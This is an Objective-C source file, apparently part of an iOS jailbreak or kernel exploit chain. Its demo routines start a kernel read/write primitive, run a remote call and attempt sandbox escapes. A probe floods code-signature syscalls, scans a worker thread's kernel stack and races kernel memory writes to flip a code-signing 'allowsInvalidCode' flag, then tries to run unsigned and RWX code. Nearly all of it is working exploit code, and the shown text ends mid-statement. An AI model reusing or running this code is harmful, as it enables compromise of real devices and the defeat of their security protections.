#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <mach-o/dyld.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <setjmp.h>
#import <signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);
extern int syscall(int number, ...);
extern kern_return_t mach_vm_remap(vm_map_t target_task, uint64_t *target_address, uint64_t size,
                                  uint64_t mask, int flags, vm_map_t src_task, uint64_t src_address,
                                  boolean_t copy, vm_prot_t *cur_prot, vm_prot_t *max_prot, vm_inherit_t inheritance);
extern void sys_icache_invalidate(void *addr, size_t size);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

#define P1L_NMODES 6

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;
static uint64_t P1lRd64(const uint8_t* p) { uint64_t v = 0; memcpy(&v, p, 8); return v; }
static uint32_t P1lRd32(const uint8_t* p) { uint32_t v = 0; memcpy(&v, p, 4); return v; }
static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}
static uint64_t TXMP1Read64(uint64_t addr) { uint64_t v = 0; TXMP1Read(addr, &v, 8); return v; }

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gECycles = 0;
static volatile int gP1lMode = 0;
static volatile uint64_t gP1lOps[P1L_NMODES];
static volatile uint64_t gP1lOK[P1L_NMODES];
static volatile uint32_t gP1lErr[P1L_NMODES];

typedef struct {
    int64_t fs_file_start;
    uint64_t fs_blob_start;
    uint64_t fs_blob_size;
    uint64_t fs_fsignatures_size;
    char fs_cdhash[20];
    int fs_hash_type;
} P1lFSigs;

static uint8_t* gSigBuf = NULL;
static uint64_t gSigSize = 0;
static uint64_t gSigFileOff = 0;
static int gMainFd = -1;
static char gMachoPaths[12][1024];
static int gNMacho = 0;
static uint64_t gArenaBase = 0;

static BOOL P1lGetCodeSig(const char* path, uint64_t* dataoff, uint64_t* datasize) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return NO;
    uint8_t hdr[4096];
    ssize_t n = read(fd, hdr, sizeof(hdr));
    if (n < 64) { close(fd); return NO; }
    uint32_t magic = P1lRd32(hdr);
    if (magic != 0xfeedfacf) { close(fd); return NO; }
    uint32_t ncmds = P1lRd32(hdr + 16);
    uint32_t sizeofcmds = P1lRd32(hdr + 20);
    if (sizeofcmds < 32 || sizeofcmds > sizeof(hdr) - 32 || (uint32_t)n < 32 + sizeofcmds) {
        if (lseek(fd, 0, SEEK_SET) < 0) { close(fd); return NO; }
        uint8_t* full = (uint8_t*)malloc(sizeofcmds + 32);
        ssize_t r2 = read(fd, full, sizeofcmds + 32);
        if (r2 < (ssize_t)(32 + sizeofcmds)) { free(full); close(fd); return NO; }
        memcpy(hdr, full, 0); // keep hdr small unused
        uint32_t off = 32;
        BOOL found = NO;
        for (uint32_t i = 0; i < ncmds && off + 16 <= 32 + sizeofcmds; i++) {
            uint32_t cmd = P1lRd32(full + off);
            uint32_t csz = P1lRd32(full + off + 4);
            if (csz < 8) break;
            if (cmd == 0x1d && csz >= 16) {
                *dataoff = P1lRd32(full + off + 8);
                *datasize = P1lRd32(full + off + 12);
                found = YES; break;
            }
            off += csz;
        }
        free(full); close(fd);
        return found && *datasize > 0x100 && *datasize < 0x500000;
    }
    uint32_t off = 32;
    BOOL found = NO;
    for (uint32_t i = 0; i < ncmds && off + 16 <= 32 + sizeofcmds; i++) {
        uint32_t cmd = P1lRd32(hdr + off);
        uint32_t csz = P1lRd32(hdr + off + 4);
        if (csz < 8) break;
        if (cmd == 0x1d && csz >= 16) {
            *dataoff = P1lRd32(hdr + off + 8);
            *datasize = P1lRd32(hdr + off + 12);
            found = YES; break;
        }
        off += csz;
    }
    close(fd);
    return found && *datasize > 0x100 && *datasize < 0x500000;
}

static int P1lMakeTmpFd(const char* tmpDir, int tag) {
    char p[1200];
    snprintf(p, sizeof(p), "%sp1l_%u_%d.bin", tmpDir, (unsigned int)getpid(), tag);
    int fd = open(p, O_RDWR | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) unlink(p);
    return fd;
}

static void* P1lWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    char tmpDir[1024] = {0};
    char mainExe[1024] = {0};
    @autoreleasepool {
        NSString* td = NSTemporaryDirectory();
        if (td) strlcpy(tmpDir, [td UTF8String], sizeof(tmpDir));
        NSString* ep = [[NSBundle mainBundle] executablePath];
        if (ep) strlcpy(mainExe, [ep UTF8String], sizeof(mainExe));
        NSString* bp = [[NSBundle mainBundle] bundlePath];
        if (bp) {
            NSFileManager* fm = [NSFileManager defaultManager];
            NSDirectoryEnumerator* en = [fm enumeratorAtPath:bp];
            NSString* rel;
            while ((rel = [en nextObject]) != nil && gNMacho < 12) {
                if (![rel.pathExtension isEqualToString:@""] && ![rel.pathExtension isEqualToString:@"dylib"]) {
                    // Only inspect extensionless binaries or .dylib; skip resources quickly by extension
                    if (![rel.pathExtension isEqualToString:@"dylib"]) continue;
                }
                NSString* full = [bp stringByAppendingPathComponent:rel];
                uint64_t doff = 0, dsz = 0;
                if (P1lGetCodeSig([full UTF8String], &doff, &dsz)) {
                    strlcpy(gMachoPaths[gNMacho], [full UTF8String], 1024);
                    gNMacho++;
                }
            }
        }
    }
    if (mainExe[0]) {
        uint64_t doff = 0, dsz = 0;
        if (P1lGetCodeSig(mainExe, &doff, &dsz)) {
            int fd = open(mainExe, O_RDONLY);
            if (fd >= 0) {
                uint8_t* b = (uint8_t*)malloc(dsz);
                if (b && pread(fd, b, dsz, (off_t)doff) == (ssize_t)dsz) {
                    gSigBuf = b; gSigSize = dsz; gSigFileOff = doff;
                } else if (b) free(b);
                close(fd);
            }
        }
        if (gNMacho < 12) { strlcpy(gMachoPaths[gNMacho], mainExe, 1024); gNMacho++; }
        gMainFd = open(mainExe, O_RDONLY);
    }
    // Pre-map executable pages of our own main binary for mach_vm_remap carrier
    void* execSrc = NULL;
    if (gMainFd >= 0) execSrc = mmap(NULL, 0x10000, PROT_READ | PROT_EXEC, MAP_PRIVATE, gMainFd, 0);
    if (execSrc == MAP_FAILED) execSrc = NULL;
    // Reserve 64MB arena for MAP_FIXED / mach_vm_remap carriers
    void* ar = mmap(NULL, 0x4000000, PROT_NONE, MAP_PRIVATE | MAP_ANON, -1, 0);
    if (ar != MAP_FAILED) gArenaBase = (uint64_t)ar;

    TXMP1_LOG(@"P1l worker ready sigSize=%llu sigOff=%llu nMacho=%d mainFd=%d execSrc=%p arena=%#llx",
              (unsigned long long)gSigSize, (unsigned long long)gSigFileOff, gNMacho, gMainFd, execSrc,
              (unsigned long long)gArenaBase);

    int curTmpFd = P1lMakeTmpFd(tmpDir, 0);
    int tmpGen = 0;
    uint64_t keyCounter = 0x200000;
    gEStage = 1;
    int lastMode = -1;
    uint64_t localOps = 0, localOK = 0;
    uint32_t lastErr = 0;
    uint64_t rot = 0;

    while (!gEStop) {
        int m = gP1lMode;
        if (m < 0 || m >= P1L_NMODES) m = 0;
        if (m != lastMode) {
            if (lastMode >= 0) {
                gP1lOps[lastMode] = localOps; gP1lOK[lastMode] = localOK; gP1lErr[lastMode] = lastErr;
            }
            localOps = 0; localOK = 0; lastErr = 0; lastMode = m;
        }
        P1lFSigs fs;
        memset(&fs, 0, sizeof(fs));
        long ret = 0;
        int err = 0;
        switch (m) {
            case 0: {
                // F_ADDSIGS on fresh unlinked tmp vnode with unique fs_file_start
                if ((rot % 512) == 511 || curTmpFd < 0) {
                    if (curTmpFd >= 0) close(curTmpFd);
                    curTmpFd = P1lMakeTmpFd(tmpDir, ++tmpGen);
                }
                fs.fs_file_start = (int64_t)keyCounter++;
                fs.fs_blob_start = (uint64_t)gSigBuf;
                fs.fs_blob_size = gSigSize;
                if (gSigBuf && curTmpFd >= 0) ret = syscall(406, curTmpFd, 59, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
                break;
            }
            case 1: {
                // F_ADDSIGS on main binary vnode with unique fs_file_start
                fs.fs_file_start = (int64_t)keyCounter++;
                fs.fs_blob_start = (uint64_t)gSigBuf;
                fs.fs_blob_size = gSigSize;
                if (gSigBuf && gMainFd >= 0) ret = syscall(406, gMainFd, 59, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
                break;
            }
            case 2: {
                // F_ADDFILESIGS on main binary vnode, unique fs_file_start, wrapped fs_blob_start to point at gSigFileOff
                uint64_t k = keyCounter++;
                fs.fs_file_start = (int64_t)k;
                fs.fs_blob_start = gSigFileOff - k;
                fs.fs_blob_size = gSigSize;
                if (gSigBuf && gMainFd >= 0) ret = syscall(406, gMainFd, 61, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
                break;
            }
            case 3: {
                // F_ADDFILESIGS_FOR_DYLD_SIM on main binary embedded sig (cache-hit revalidation path)
                fs.fs_file_start = 0;
                fs.fs_blob_start = gSigFileOff;
                fs.fs_blob_size = gSigSize;
                fs.fs_fsignatures_size = sizeof(fs);
                if (gSigBuf && gMainFd >= 0) ret = syscall(406, gMainFd, 83, &fs); else { ret = -1; err = 22; }
                if (ret < 0 && !err) err = errno;
                break;
            }
            case 4: {
                // Signed PROT_EXEC mmap at varying addresses + page touch
                if (gNMacho > 0 && gArenaBase) {
                    const char* mp = gMachoPaths[rot % gNMacho];
                    int mfd = (rot % gNMacho == 0 && gMainFd >= 0) ? dup(gMainFd) : open(mp, O_RDONLY);
                    if (mfd >= 0) {
                        size_t mlen = 0x10000;
                        uint64_t slot = (rot % 512);
                        void* hint = (void*)(gArenaBase + slot * 0x20000);
                        void* p = mmap(hint, mlen, PROT_READ | PROT_EXEC, MAP_PRIVATE | MAP_FIXED, mfd, 0);
                        if (p != MAP_FAILED) {
                            volatile uint64_t sum = 0;
                            for (int pg = 0; pg < (int)(mlen / 0x4000); pg++) sum += *(volatile uint8_t*)((uint8_t*)p + pg * 0x4000);
                            (void)sum;
                            munmap(p, mlen);
                            ret = 0;
                        } else { ret = -1; err = errno; }
                        close(mfd);
                    } else { ret = -1; err = errno; }
                }
                break;
            }
            case 5: {
                // mach_vm_remap of signed executable pages to fresh addresses
                if (execSrc && gArenaBase) {
                    uint64_t dst = gArenaBase + ((rot % 256) * 0x40000) + 0x800000;
                    uint64_t src = (uint64_t)execSrc;
                    vm_prot_t cp = 0, mp = 0;
                    kern_return_t kr = mach_vm_remap(mach_task_self(), &dst, 0x10000, 0, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE,
                                                     mach_task_self(), src, 1, &cp, &mp, VM_INHERIT_NONE);
                    if (kr == KERN_SUCCESS) {
                        volatile uint64_t sum = 0;
                        for (int pg = 0; pg < 4; pg++) sum += *(volatile uint8_t*)((uint8_t*)dst + pg * 0x4000);
                        (void)sum;
                        munmap((void*)dst, 0x10000);
                        ret = 0;
                    } else { ret = -1; err = (uint32_t)kr; }
                } else { ret = -1; err = 22; }
                break;
            }
        }
        localOps++;
        if (ret == 0) localOK++; else if (!err) err = errno;
        lastErr = (uint32_t)err;
        rot++;
        if ((localOps & 0xf) == 0) {
            gP1lOps[m] = localOps; gP1lOK[m] = localOK; gP1lErr[m] = lastErr;
            gECycles++;
        }
    }
    if (curTmpFd >= 0) close(curTmpFd);
    gP1lOps[lastMode >= 0 ? lastMode : 0] = localOps;
    gP1lOK[lastMode >= 0 ? lastMode : 0] = localOK;
    gP1lErr[lastMode >= 0 ? lastMode : 0] = lastErr;
    return NULL;
}

typedef struct {
    uint64_t pPtr, csPtr, o;
    uint32_t pOff, csOff, sel, origQ0Hi, na, nout;
    int isCatA;
} P1lCand;

static sigjmp_buf gP1lJmp;
static void P1lSigHandler(int sig) { siglongjmp(gP1lJmp, sig); }

static void P1lPostDeinitExecTest(void) {
    struct sigaction sa; memset(&sa, 0, sizeof(sa)); sa.sa_handler = P1lSigHandler;
    sigaction(SIGSEGV, &sa, NULL); sigaction(SIGBUS, &sa, NULL); sigaction(SIGILL, &sa, NULL);
    int jv = sigsetjmp(gP1lJmp, 1);
    if (jv != 0) { TXMP1_LOG(@"POSTEXEC signal caught sig=%d", jv); return; }
    void* p = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    if (p == MAP_FAILED) { TXMP1_LOG(@"POSTEXEC anon RW mmap failed errno=%d", errno); return; }
    uint32_t code[2] = {0xd2800540u, 0xd65f03c0u}; // mov x0, #42; ret
    memcpy(p, code, 8);
    sys_icache_invalidate(p, 8);
    int mr = mprotect(p, 0x4000, PROT_READ | PROT_EXEC);
    int me = errno;
    uint32_t csf = 0; csops(getpid(), 0, &csf, 4);
    TXMP1_LOG(@"POSTEXEC after-deinit mprotect RX ret=%d errno=%d csops=%#x", mr, me, csf);
    if (mr == 0) {
        int r = ((int(*)(void))p)();
        TXMP1_LOG(@"POSTEXEC CALLED UNSIGNED CODE ret=%d (expect 42)", r);
    }
    void* rwx = mmap(NULL, 0x4000, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANON, -1, 0);
    int re = errno;
    TXMP1_LOG(@"POSTEXEC RWX mmap=%p errno=%d", rwx, re);
    if (rwx != MAP_FAILED) {
        memcpy(rwx, code, 8); sys_icache_invalidate(rwx, 8);
        int r2 = ((int(*)(void))rwx)();
        TXMP1_LOG(@"POSTEXEC CALLED RWX ret=%d (expect 42)", r2);
    }
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1l (fcntl codesig carriers + signed mmap/remap scan + tightly-gated wrapper-frame sel41 race)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly: %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint16_t asType24 = 0xffff;
      TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0;
      TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS=%#llx type24=%u allow0=%u csflags=%#x pmap=%#llx map=%#llx", (unsigned long long)txmAS, asType24, allow0, csflags0, (unsigned long long)pmap, (unsigned long long)map);

      gEStage = 0; gEStop = 0; gEPort = 0; gECycles = 0; gP1lMode = 0;
      for (int i = 0; i < P1L_NMODES; i++) { gP1lOps[i] = 0; gP1lOK[i] = 0; gP1lErr[i] = 0; }
      pthread_t wth;
      pthread_create(&wth, NULL, P1lWorker, NULL);
      for (int i = 0; i < 4000 && gEStage != 1; i++) usleep(1000);
      for (int i = 0; i < 2000 && gEPort == 0; i++) usleep(1000);
      __sync_synchronize();

      uint64_t wThreadPort = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      uint64_t ksBase = 0;
      if (rok && wThreadPort >= gKmapMin && wThreadPort < gKmapMax) {
          uint64_t ksRaw = TXMP1Read64(wThreadPort + 0xf0);
          uint64_t ssRaw = TXMP1Read64(wThreadPort + 0x150);
          uint64_t ssCanon = RCDemoPointerForAccess(ssRaw);
          if ((ksRaw & 0x3fffULL) == 0 && ksRaw >= gKmapMin && ksRaw + 0x4000 <= gKmapMax && ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000) {
              ksBase = ksRaw;
          }
      }
      TXMP1_LOG(@"wThreadPort=%#llx ksBase=%#llx verified=%d", (unsigned long long)wThreadPort, (unsigned long long)ksBase, ksBase != 0);

      uint8_t* buf = (uint8_t*)malloc(0x4000);
      double modeTargetRate[P1L_NMODES]; for (int i = 0; i < P1L_NMODES; i++) modeTargetRate[i] = 0;
      const uint64_t modQ0 = 0x0100000000000029ULL; // sel=41, failure_fatal=0, failure_silent=1

      if (ksBase && asType24 != 1) {
          // Phase 1: empirical scan of 6 carrier modes (2.0s each = ~12s)
          for (int m = 0; m < P1L_NMODES; m++) {
              gP1lMode = m; __sync_synchronize();
              usleep(20000);
              uint64_t ops0 = gP1lOps[m], ok0 = gP1lOK[m];
              uint32_t sh[64] = {0}, n0h[64] = {0};
              uint64_t strict = 0, catA = 0, catB = 0, n0tot = 0;
              int snaps = 0;
              struct timespec s0, sn;
              clock_gettime(CLOCK_MONOTONIC, &s0);
              while (1) {
                  clock_gettime(CLOCK_MONOTONIC, &sn);
                  double el = (double)(sn.tv_sec - s0.tv_sec) + (double)(sn.tv_nsec - s0.tv_nsec) / 1e9;
                  if (el >= 2.0) break;
                  snaps++;
                  if (krw_kreadbuf(ksBase, buf, 0x4000) != KRWStatusOK) continue;
                  for (uint32_t o = 0x40; o <= 0x3e00; o += 8) {
                      uint64_t csPtr = P1lRd64(buf + o + 8);
                      if (csPtr != ksBase + o + 0xd8) continue;
                      uint64_t pPtr = P1lRd64(buf + o);
                      if ((pPtr & 7) || pPtr < csPtr || (pPtr - csPtr) > 0x50 || ((pPtr - csPtr) & 0xf)) continue;
                      uint32_t pOff = (uint32_t)(pPtr - ksBase);
                      uint32_t csOff = (uint32_t)(csPtr - ksBase);
                      if (pOff + 0x20 > 0x4000 || csOff + 8 > 0x4000 || pOff < 0x100) continue;
                      uint32_t sel = P1lRd32(buf + pOff);
                      uint32_t na = P1lRd32(buf + pOff + 0xc);
                      uint32_t nout = P1lRd32(buf + pOff + 0x10);
                      if (sel < 1 || sel > 56 || na > 7 || nout > 8) continue;
                      uint64_t regs0 = P1lRd64(buf + o + 0x18);
                      if (regs0 < 0x1000000ULL || regs0 >= 0xffffff0000000000ULL) continue;
                      strict++; sh[sel]++;
                      uint64_t c0 = P1lRd64(buf + csOff);
                      if (nout == 0 && na >= 1 && na <= 5 && sel != 41) {
                          if (c0 == txmAS) { catA++; }
                          else { n0tot++; n0h[sel]++; if (sel == 21 || sel == 24) catB++; }
                      }
                  }
              }
              double secs = 2.0;
              double opsRate = (double)(gP1lOps[m] - ops0) / secs;
              uint64_t okOps = gP1lOK[m] - ok0;
              modeTargetRate[m] = (double)(catA + catB) / secs;
              NSString* hs = @"", *nh = @"";
              for (int s = 1; s <= 56; s++) {
                  if (sh[s]) hs = [hs stringByAppendingFormat:@"%u:%u ", s, sh[s]];
                  if (n0h[s]) nh = [nh stringByAppendingFormat:@"%u:%u ", s, n0h[s]];
              }
              TXMP1_LOG(@"SCAN m=%d snaps=%d ops/s=%.0f okFrac=%.3f strict/s=%.0f catA/s=%.0f catB/s=%.0f n0tot=%llu lastErr=%u hist={%@} n0hist={%@}",
                        m, snaps, opsRate, opsRate > 0 ? (double)okOps / (opsRate * secs) : 0.0,
                        (double)strict / secs, (double)catA / secs, (double)catB / secs, (unsigned long long)n0tot,
                        gP1lErr[m], hs, nh);
          }

          // Phase 2: race on best modes (interleave top 2 if close, else best)
          int bestM = 0;
          for (int m = 1; m < P1L_NMODES; m++) if (modeTargetRate[m] > modeTargetRate[bestM]) bestM = m;
          int bestSum = 0; for (int m = 0; m < P1L_NMODES; m++) bestSum += (int)modeTargetRate[m];
          TXMP1_LOG(@"RACE START bestMode=%d bestRate=%.0f sumRates=%d", bestM, modeTargetRate[bestM], bestSum);

          uint64_t wOK = 0, landed = 0, strictSeen = 0, catAseen = 0, catBseen = 0;
          BOOL hit = NO;
          uint8_t allowAfter = allow0;
          struct timespec tsStart, tsNow, tsLog;
          clock_gettime(CLOCK_MONOTONIC, &tsStart);
          tsLog = tsStart;
          int snapCount = 0;
          gP1lMode = bestM; __sync_synchronize();

          while (!hit) {
              snapCount++;
              if (krw_kreadbuf(ksBase, buf, 0x4000) == KRWStatusOK) {
                  P1lCand cands[16];
                  int nc = 0;
                  for (uint32_t o = 0x40; o <= 0x3e00 && nc < 16; o += 8) {
                      uint64_t csPtr = P1lRd64(buf + o + 8);
                      if (csPtr != ksBase + o + 0xd8) continue;
                      uint64_t pPtr = P1lRd64(buf + o);
                      if ((pPtr & 7) || pPtr < csPtr || (pPtr - csPtr) > 0x50 || ((pPtr - csPtr) & 0xf)) continue;
                      uint32_t pOff = (uint32_t)(pPtr - ksBase);
                      uint32_t csOff = (uint32_t)(csPtr - ksBase);
                      if (pOff + 0x20 > 0x4000 || csOff + 8 > 0x4000 || pOff < 0x100) continue;
                      uint32_t sel = P1lRd32(buf + pOff);
                      uint32_t na = P1lRd32(buf + pOff + 0xc);
                      uint32_t nout = P1lRd32(buf + pOff + 0x10);
                      if (sel < 1 || sel > 56 || sel == 41 || sel == 2 || nout != 0 || na < 1 || na > 5) continue;
                      uint64_t regs0 = P1lRd64(buf + o + 0x18);
                      if (regs0 < 0x1000000ULL || regs0 >= 0xffffff0000000000ULL) continue;
                      uint64_t c0 = P1lRd64(buf + csOff);
                      BOOL isA = (c0 == txmAS);
                      BOOL isB = (!isA && (sel == 21 || sel == 24));
                      strictSeen++;
                      if (!isA && !isB) continue;
                      if (isA) catAseen++; else catBseen++;
                      cands[nc].pPtr = pPtr; cands[nc].csPtr = csPtr; cands[nc].o = o;
                      cands[nc].pOff = pOff; cands[nc].csOff = csOff; cands[nc].sel = sel;
                      cands[nc].na = na; cands[nc].nout = nout; cands[nc].isCatA = isA ? 1 : 0;
                      nc++;
                  }
                  for (int ci = 0; ci < nc && !hit; ci++) {
                      uint64_t pA = cands[ci].pPtr;
                      uint64_t cA = cands[ci].csPtr;
                      uint32_t oSel = cands[ci].sel;
                      int maxR = cands[ci].isCatA ? 32 : 24;
                      for (int r = 0; r < maxR; r++) {
                          if (!cands[ci].isCatA) {
                              // Category B: ensure cs[0] == txmAS first, verify p still un-read original selector, then arm p
                              if (krw_kwrite64_exact_noreadback(cA, txmAS) != KRWStatusOK) break;
                              wOK++;
                              uint64_t preQ = 0;
                              if (!TXMP1Read(pA, &preQ, 8)) break;
                              if ((uint32_t)(preQ & 0xffffffffULL) != oSel) { landed++; break; }
                          }
                          if (krw_kwrite64_exact_noreadback(pA, modQ0) != KRWStatusOK) break;
                          wOK++;
                          uint64_t nq = 0;
                          if (!TXMP1Read(pA, &nq, 8)) break;
                          uint32_t nsel = (uint32_t)(nq & 0xffffffffULL);
                          if (nsel != oSel) { landed++; break; }
                      }
                      uint8_t ab = 0;
                      if (TXMP1Read(txmAS + 0x30, &ab, 1) && (ab & 1)) {
                          hit = YES; allowAfter = ab;
                          TXMP1_LOG(@"RACE HIT! allowsInvalidCode=%u after wOK=%llu snaps=%d catAseen=%llu catBseen=%llu",
                                    ab, (unsigned long long)wOK, snapCount, (unsigned long long)catAseen, (unsigned long long)catBseen);
                          break;
                      }
                  }
              }
              clock_gettime(CLOCK_MONOTONIC, &tsNow);
              double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
              double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
              if (sinceLog >= 1.0 || hit) {
                  tsLog = tsNow;
                  uint8_t abNow = 0; TXMP1Read(txmAS + 0x30, &abNow, 1); allowAfter = abNow;
                  TXMP1_LOG(@"RACE t=%.1fs mode=%d snaps=%d strictSeen=%llu catA=%llu catB=%llu wOK=%llu landed=%llu allow=%u ops=%llu",
                            elapsed, (int)gP1lMode, snapCount, (unsigned long long)strictSeen,
                            (unsigned long long)catAseen, (unsigned long long)catBseen,
